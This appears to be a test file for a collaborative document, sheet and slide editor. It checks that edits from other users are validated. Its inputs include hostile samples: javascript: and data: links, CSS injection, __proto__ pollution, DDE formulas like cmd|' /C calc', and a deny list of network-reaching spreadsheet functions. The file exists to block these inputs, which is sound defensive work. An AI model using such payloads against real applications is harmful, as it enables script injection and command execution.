import assert from 'node:assert/strict';

// What another person's app may send into a shared document (22 Dec 2026): every change this app itself makes passes
// (the randomized tests check that for each step), and changes that would do something else are refused.
const { goodOps, goodStart } = await import('../src/platform/studio/together/shared/checkOps');
{
  const {emptySheetDocument}=await import('../src/platform/sheets/shared/sheetDocument');
  const {applyPatch}=await import('../src/platform/sheets/shared/sheetOps');
  const {graphWorksheetPatch}=await import('../src/platform/sheets/shared/sheetGraphReference');
  const doc=emptySheetDocument('local-sheet','Local');
  const ref={version:1,kind:'sheet',documentId:doc.id,elementId:'protected',sealed:'opaque'.repeat(10)} as const;
  assert.equal(goodStart('sheet',{doc,lines:[]}),true);
  applyPatch(doc,graphWorksheetPatch(doc,ref));
  assert.equal(goodStart('sheet',{doc,lines:[]}),false);
  assert.equal(goodOps('sheet',[['set','protected','graphReference',ref,{}]]),false);
}

const good = (kind: 'sheet' | 'document' | 'deck', ...ops: unknown[]) => goodOps(kind, ops);

assert.ok(good('document', ['add', 'p1', 'blocks', null, { kind: 'paragraph' }, { words: [[{ text: 'Hello', href: 'https://example.org' }], 0] }], ['set', 'p1', 'align', 'center'], ['drop', 'p1']));
assert.ok(good('document', ['text', 'p1', 'words', [['a', 0, 2]], [[['a', 3], [{ text: 'x' }], 4]], [[['a', 0, 1], { bold: true, color: null }]]]));
assert.ok(good('sheet', ['cells', 's1', [[0, 'abc#4', { c: { v: 12, f: 'A1*2' }, s: 0, link: 'https://example.org', note: { text: 'Check' } }]], [{ 'font.color': '#ff0000', fill: { color: '#00ff00' } }], {}]));
assert.ok(good('sheet', ['set', 's1', 'freeze', { rows: 1, columns: 0 }, {}], ['cells', 's1', [[1, 1, { link: "#'Sheet 2'!A1" }], [1, 2, { link: 'mailto:a@example.org' }]], [], {}]));
assert.ok(good('deck', ['set', 'slide', 'background', '#102030'], ['add', 'x', 'shapes|slide', null, { kind: 'text', x: 1, y: 2, w: 3, h: 4, color: 'rgb(1, 2, 3)' }, { text: [[{ text: 'Depth' }], 0] }]));

const words = (run: object) => ['add', 'p', 'blocks', null, { kind: 'paragraph' }, { words: [[run], 0] }];
for (const href of ['javascript:alert(1)', ' java\nscript:alert(1)', 'JAVASCRIPT:x', 'data:text/html,x', 'vbscript:x', 'blob:x', 5]) {
  assert.ok(!good('document', words({ text: 'x', href })), String(href));
  assert.ok(!good('sheet', ['cells', 's1', [[0, 0, { link: href }]], [], {}]), String(href));
  assert.ok(!good('document', ['set', 'source:1', 'url', href]), String(href));
}
for (const color of ['url(https://example.org/a.png)', 'red; background: x', 'expression(1)"', 5, {}]) { assert.ok(!good('document', words({ text: 'x', color })), String(color)); assert.ok(!good('deck', ['set', 's', 'background', color]), String(color)); }
assert.ok(!good('sheet', ['cells', 's1', [[0, 0, { s: 0 }]], [{ 'font.color': 'url(x)' }], {}]));
assert.ok(!good('sheet', ['cells', 's1', [[0, 0, { s: 0 }]], [{ fill: { color: 'url(x)' } }], {}]));
const forged = JSON.parse('{"kind":"paragraph","__proto__":{"admin":true}}');
assert.ok(!good('document', ['add', 'p', 'blocks', null, forged, {}]));
assert.ok(!good('document', ['set', 'p', '__proto__', 'x']) && !good('sheet', ['set', 's1', 'table/__proto__/name', 'x', {}]));
assert.ok(!good('document', words({ text: 5 })) && !good('document', words({ text: 'x', onclick: 'y' })) && !good('document', ['set', 'c', 'text', { toString: 1 }]));
assert.ok(!good('document', ['cells', 's1', [], [], {}]) && !good('sheet', ['add', 'p', 'blocks', null, {}, {}]) && !good('sheet', ['constructor']) && !good('sheet', 'cells') && !good('sheet', ['take', 's1', 'rows', [['a', 1, -5]]]));
// A start: the document another app says everyone begins from.
const { emptySheetDocument } = await import('../src/platform/sheets/shared/sheetDocument');
const part = (texts: unknown, fields: unknown = { kind: 'paragraph' }) => ({ lists: [['blocks', ['p']]], parts: [['', '', { title: 'Quay' }, []], ['p', 'blocks', fields, texts]] });
assert.ok(goodStart('document', part([['words', [{ text: 'Hello' }], [{ by: 'a', from: 0, count: 5 }, { by: 'b', from: 0, count: 2, gone: true }]]])));
assert.ok(!goodStart('document', part([['words', [{ text: 'Hello' }], [{ by: 'a', from: 0, count: 4 }]]])), 'letters without a name');
assert.ok(!goodStart('document', part([['words', [{ text: 'Hello', href: 'javascript:x' }], [{ by: 'a', from: 0, count: 5 }]]])));
assert.ok(!goodStart('document', part([], { kind: 'paragraph', url: 'javascript:x' })) && !goodStart('document', { lists: [], parts: [] }) && !goodStart('document', null) && !goodStart('sheet', part([])));
const sheet = emptySheetDocument('s', 'Tide'), start = (change: (doc: any) => void) => { const doc = structuredClone(sheet); change(doc); return { doc, lines: [] }; };
assert.ok(goodStart('sheet', start(doc => { doc.sheets[0].cells.A1 = { v: 1, link: 'https://example.org' }; })));
assert.ok(!goodStart('sheet', start(doc => { doc.sheets[0].cells.A1 = { v: 1, link: 'javascript:x' }; })) && !goodStart('sheet', start(doc => { doc.sheets = []; })) && !goodStart('sheet', start(doc => { doc.styles.push({ fill: { color: 'url(x)' } }); })));
assert.ok(!goodStart('sheet', { ...start(() => undefined), lines: [['s', 5, []]] }));
// An address of a picture, a file or data has no place anywhere but in a link, and no editor opens a link by itself.
for (const address of ['https://example.org/a.png', '//example.org/a.png', ' h\nttps://example.org', 'file:///etc/hosts', '\\\\host\\share', 'data:image/png;base64,x', 'blob:x', 'other-app://open']) {
  for (const key of ['src', 'image', 'picture', 'poster', 'something']) {
    assert.ok(!good('deck', ['set', 'el', key, address]) && !good('document', ['add', 'p', 'blocks', null, { kind: 'paragraph', [key]: address }, {}]), `${key} ${address}`);
    if (key !== 'something') assert.ok(!good('document', ['set', 'el', 'display', { view: 'chart', [key]: address }]) && !good('sheet', ['cells', 's1', [], [{ [key]: address }], {}]) && !goodStart('sheet', start(doc => { doc.sheets[0][key] = address; })), `${key} ${address}`);
  }
}
assert.ok(good('deck', ['set', 'el', 'something', 'Note: plain words']) && good('deck', ['set', 'el', 'note', 'See https://example.org']), 'words stay words');

// A formula from another person: whatever it asks for, this app reads nothing but the workbook. No function of the
// engine reaches outside, the names that do in other apps are unknown here, and nothing is requested while it computes.
const { functionNames } = await import('../src/platform/sheets/shared/formula/functions/index');
const { Workbook } = await import('../src/platform/sheets/shared/workbook');
const OUTSIDE = ['WEBSERVICE', 'IMAGE', 'FILTERXML', 'RTD', 'IMPORTDATA', 'IMPORTXML', 'IMPORTHTML', 'IMPORTFEED', 'IMPORTRANGE', 'GOOGLEFINANCE', 'STOCKHISTORY', 'CUBEVALUE', 'SQL.REQUEST', 'CALL', 'REGISTER.ID', 'EXEC', 'DDE', 'QUERY', 'DATASET', 'RECORD'];
assert.deepEqual(OUTSIDE.filter(name => functionNames().includes(name)), []);
const asked: string[] = [], was = globalThis.fetch; globalThis.fetch = (async (input: unknown) => { asked.push(String(input)); throw Error('no network'); }) as typeof fetch;
try {
  const book = new Workbook(); book.addSheet('S'); book.setCell('S', 0, 0, { value: 'https://example.org/x' });
  const formulas = [...OUTSIDE.map(name => `${name}("https://example.org/x")`), 'HYPERLINK("https://example.org/x")', "'https://example.org/[a.xlsx]Tide'!A1", "'file:///etc/[hosts]a'!A1", "cmd|' /C calc'!A0", 'INDIRECT("[a.xlsx]Tide!A1")'];
  formulas.forEach((formula, row) => book.setCell('S', row, 1, { formula }));
  book.recalculate();
  for (const [row, formula] of formulas.entries()) { const { value } = book.get('S', row, 1); if (formula.startsWith('HYPERLINK')) assert.equal(value, 'https://example.org/x'); else assert.ok(value !== null && typeof value === 'object', `${formula} gives an error, not ${JSON.stringify(value)}`); }
} finally { globalThis.fetch = was; }
assert.deepEqual(asked, [], 'nothing outside is asked');
// This app runs none of them, but another office program would: in a sheet that others wrote in, they go into a file as
// text, and one line says so. What the person's own file holds stays, also when its row has moved.
{
  const { emptySheetDocument } = await import('../src/platform/sheets/shared/sheetDocument'), { openSheetFile, saveOdsFile, saveXlsxFile } = await import('../src/platform/sheets/server/sheetFiles'), { patchOriginal } = await import('../src/platform/studio/originals/server/patchOriginal');
  const inside = ['SUM(A1:A3)', 'LET(x,A1,x*2)', "'My tide'!A1+1", 'INDIRECT("A1")', 'TAX(100)'], outside = [...OUTSIDE.map(name => `${name}("https://example.org/x?"&A1)`), 'IF(A1>0,WEBSERVICE("https://example.org/"&A1),0)', 'LET(WEBSERVICE,1,WEBSERVICE("https://example.org"))', "'https://example.org/[a.xlsx]Tide'!A1", "'file:///etc/[hosts]a'!A1", "cmd|' /C calc'!A0", 'UNKNOWNTHING(1)', 'GETIT("https://example.org")', 'FOUND+1'];
  const sheet = (others: boolean): any => { const doc: any = { ...emptySheetDocument('s', 'Tide'), ...(others ? { others: true } : {}) }; doc.sheets[0].cells = { A1: { v: 4 }, ...Object.fromEntries([...inside, ...outside].map((f, at) => [`B${at + 1}`, { f }])) }; doc.sheets.push({ id: 's2', name: 'My tide', cells: { A1: { v: 9 } } });
    doc.names = [{ name: 'TAX', formula: 'LAMBDA(x,x*0.2)' }, { name: 'FOUND', formula: 'GETIT("https://example.org")' }, { name: 'GETIT', formula: 'LAMBDA(x,WEBSERVICE(x))' }]; doc.sheets[0].formatRules = [{ areas: ['A1:A3'], kind: 'cells', test: { kind: 'formula', formula: 'WEBSERVICE("https://example.org/"&A1)="1"' }, style: { bold: true } }, { areas: ['A1:A3'], kind: 'cells', test: { kind: 'formula', formula: 'A1>2' }, style: { bold: true } }]; return doc; };
  for (const [save, name] of [[saveXlsxFile, 'tide.xlsx'], [saveOdsFile, 'tide.ods']] as const) {
    const saved = await save(sheet(true)), cells: any = openSheetFile(saved.bytes, name, 'back').sheets[0].cells, back = openSheetFile(saved.bytes, name, 'back');
    inside.forEach((formula, at) => assert.equal(typeof cells[`B${at + 1}`].f, 'string', `${name}: ${formula} is still a formula`));
    outside.forEach((formula, at) => { const cell = cells[`B${inside.length + at + 1}`]; assert.equal(cell.f, undefined, `${name}: ${formula} is no formula`); assert.equal(cell.v, `=${formula}`, name); });
    assert.deepEqual(back.names.map(item => item.name), ['TAX']); assert.equal(back.sheets[0].formatRules?.length, 1);
    const said = saved.fidelity.filter(note => note.part === 'Formulas that ask outside'); assert.equal(said.length, 1); assert.match(said[0].detail, new RegExp(`^This sheet was edited together\\. ${outside.length} formulas ask for something outside it \\(Sheet1!B6, .* and ${outside.length - 5} more\\): the file holds them as text`)); assert.match(said[0].detail, /3 names or rules/);
    assert.ok(!saved.bytes.includes('WEBSERVICE') , 'packed'); assert.ok(sheet(true).sheets[0].cells.B6.f, 'the sheet here keeps its formulas');
  }
  // A sheet nobody else wrote in is saved as it is.
  const mine = sheet(false); mine.sheets[0].cells.C1 = { f: 'WEBSERVICE(A1)' }; const own = await saveXlsxFile(mine), alone: any = openSheetFile(own.bytes, 'tide.xlsx', 'own'); assert.equal(alone.sheets[0].cells.B6.f, `${OUTSIDE[0]}("https://example.org/x?"&A1)`); assert.ok(!own.fidelity.some(note => note.part === 'Formulas that ask outside'));
  // Saved back into the person's own file: their formula stays one, a row lower; the new one is text, and the person is asked.
  const doc: any = structuredClone(alone); doc.others = true; const moved: any = {}; for (const [address, cell] of Object.entries<any>(doc.sheets[0].cells)) moved[address.replace(/\d+/, row => String(Number(row) + 1))] = cell.f ? { ...cell, f: cell.f.replace(/\bA1\b/g, (text: string, at: number, all: string) => (all[at - 1] === '!' ? text : 'A2')).replace('A1:A3', 'A2:A4') } : cell; doc.sheets[0].cells = { ...moved, D9: { f: 'WEBSERVICE("https://example.net/"&B2)' }, D10: { f: 'GETIT("https://example.net/"&B2)' }, D11: { f: 'MAP(A1:A3,GETIT)' } };
  const back = await patchOriginal(own.bytes, 'tide.xlsx', 'sheet', doc, { ids: ['sheet1', 'sheet2'].map((_, at) => alone.sheets[at].id) }), read: any = openSheetFile(back.bytes, 'tide.xlsx', 'read').sheets[0].cells;
  assert.equal(read.B7.f, `${OUTSIDE[0]}("https://example.org/x?"&A2)`); assert.deepEqual([read.D9.f, read.D9.v], [undefined, '=WEBSERVICE("https://example.net/"&B2)']); assert.equal(read.B33.f, 'GETIT("https://example.org")');
  // Nor can they use a name of the person's that asks, or write another address in the cell that their formula reads.
  assert.deepEqual([read.D10.f, read.D11.f, read.C2.f, read.C2.v], [undefined, undefined, undefined, '=WEBSERVICE(A2)']); assert.deepEqual(back.losses.filter(loss => loss.what === 'Formulas').map(loss => loss.detail), ['This sheet was edited together. 4 formulas ask for something outside it (Sheet1!C2, Sheet1!D9, Sheet1!D10, Sheet1!D11): the file holds them as text, so no other program runs them.']);
}
let deep: unknown = 1; for (let n = 0; n < 40; n++) deep = [deep];
assert.ok(!good('sheet', ['set', 's1', 'freeze', deep, {}]));
console.log('Changes from other people are checked before they are kept.');
